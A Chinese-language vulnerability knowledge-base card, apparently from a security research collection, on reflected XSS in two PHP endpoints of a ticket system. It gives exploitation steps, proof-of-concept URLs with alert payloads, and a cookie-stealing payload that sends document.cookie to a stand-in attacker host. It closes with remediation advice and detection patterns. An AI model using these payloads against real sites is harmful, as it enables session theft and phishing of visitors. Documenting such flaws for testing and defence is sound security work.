---
id: web-generic-xss-repair-print-ajax-check-get-param-reflect
title: 工单系统 GET 参数直出反射型 XSS：repair_show_print.php 的 UserName 与 ajax_check.php 的 checkedproid
type: scenario
domain: web
path: web/generic/xss
technique: get-param-echo-reflected-xss-ticket-system
tags:
- web
- php
- xss
- reflected
- get-param
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1060
  verified_at: '2026-12-11T02:50:36+08:00'
  notes: 已对照原文与全部17张图片核对；checkedproid先rtrim再echo与截图源码一致，两个弹窗截图均验证；ajax_check包含conn.php、repair_show_print未授权
url: /docs/web/generic/xss/web-generic-xss-repair-print-ajax-check-get-param-reflect/
draft: false
kb_aliases:
- repair_show_print XSS
- ajax_check.php XSS
- checkedproid XSS
- UserName 反射 XSS
---

## 一句话结论

工单/客服系统的两个接口把 GET 参数原样输出到 HTML：`repair_show_print.php?UserName=<script>alert(1)</script>` 在工单票据页触发弹窗，`ajax_check.php?checkedproid=<img src=x onerror=alert(1)>` 直接 echo“传递的参数是:”加参数值；参数只做了 `rtrim` 等格式处理、无 HTML 编码，浏览器访问即可触发反射型 XSS。

## 原理

- `ajax_check.php` 的逻辑是 `$checkedproid = rtrim($_GET["checkedproid"], ","); echo "传递的参数是:".$checkedproid;`——`rtrim` 只去掉尾部逗号，不处理 `<`、`>`、引号，参数值原样进入 HTML 响应体，标签/事件处理器被浏览器解析执行。
- `repair_show_print.php` 的 `UserName` 同样被渲染进“工单记录票据”页面（查询参数与页面回显共用），`<script>alert(1)</script>` 直接执行；该入口在原文中还验证了未授权访问（不依赖登录态）。
- 为什么成立：PHP 的 `echo`/模板输出默认不做 HTML 转义，只要输出点位于 HTML 上下文且参数可控，就构成反射型 XSS；`rtrim`、`addslashes` 这类“格式/转义”函数对 HTML 语义无效，是常见误用点。
- `ajax_check.php` 顶部包含 `inc/conn.php`（该系统的鉴权 include），因此其可用性取决于登录态；`repair_show_print.php` 未包含鉴权文件，未登录即可触发，危害面更大（可钓鱼任意访问者）。

## 触发条件

- 目标系统存在 `repair_show_print.php`（UserName）或 `ajax_check.php`（checkedproid）类回显接口。
- 参数被直接输出到 HTML 响应且无 `htmlspecialchars`/实体编码；`rtrim`/`addslashes` 不等于输出编码。
- 受害者访问构造好的链接（反射型），或该参数被日志/工单页面二次展示（可升级为存储型）。

## 利用步骤

1. 探测回显：访问 `ajax_check.php?checkedproid=test`，确认页面返回“传递的参数是:test”。
2. 注入标签验证：`checkedproid=<img src=x onerror=alert(1)>`，弹窗即确认。
3. 对 `repair_show_print.php?UserName=<script>alert(1)</script>` 同样验证；该入口无需登录。
4. 换成窃取型 payload（如 `<script>new Image().src='//x/'+document.cookie</script>`），结合钓鱼链接投递；若 Cookie 为 HttpOnly，改为页面内容/表单劫持。

## PoC

```text
GET /ajax_check.php?checkedproid=<img src=x onerror=alert(1)>
-> 页面输出：传递的参数是:<img src=x onerror=alert(1)>  （弹窗）

GET /repair_show_print.php?UserName=<script>alert(1)</script>&ID=1&repairID=1&action=show
-> 工单记录票据页面执行 script（原文实测弹窗，未登录可访问）

# 窃取 Cookie 变体
?checkedproid=<script>new Image().src='//attacker/'+encodeURIComponent(document.cookie)</script>
```

## 变体与关联

- 变体：`checkedproid` 只 `rtrim` 尾部逗号，逗号在前部/中间的 payload 不受影响；若后端对参数做 `addslashes`，HTML 上下文中的反斜杠不影响标签执行。
- 变体：同一系统的 `repair_show_print.php` 的 UserName 还是 SQL 注入点（见关联卡），说明同一参数可能同时进入 SQL 与 HTML 两个上下文，测试时应分别验证。
- 关联：[[web-generic-sqli-php-unauth-username-concat-repair-print-loaduser]]（同参数 SQL 注入）、[[web-generic-xss-htmlspecialchars-single-quote-attribute]]（输出编码缺失的通用情形）。
- 差异：本卡是两个具体接口的实证，手法本身是“GET 参数直出”这一最基础反射 XSS。

## 检测与防御

- 所有输出到 HTML 的变量按上下文做编码（`htmlspecialchars($v, ENT_QUOTES, 'UTF-8')` 或模板自动转义）；不要依赖 `rtrim`/`addslashes`。
- 对 JSON/HTML 混合接口明确 `Content-Type`，避免把参数当 HTML 渲染。
- 检测：URL 参数中出现 `<script`、`onerror=`、`<img` 等标签特征；WAF 规则覆盖 GET 参数反射；浏览器端可加 CSP 降低危害。
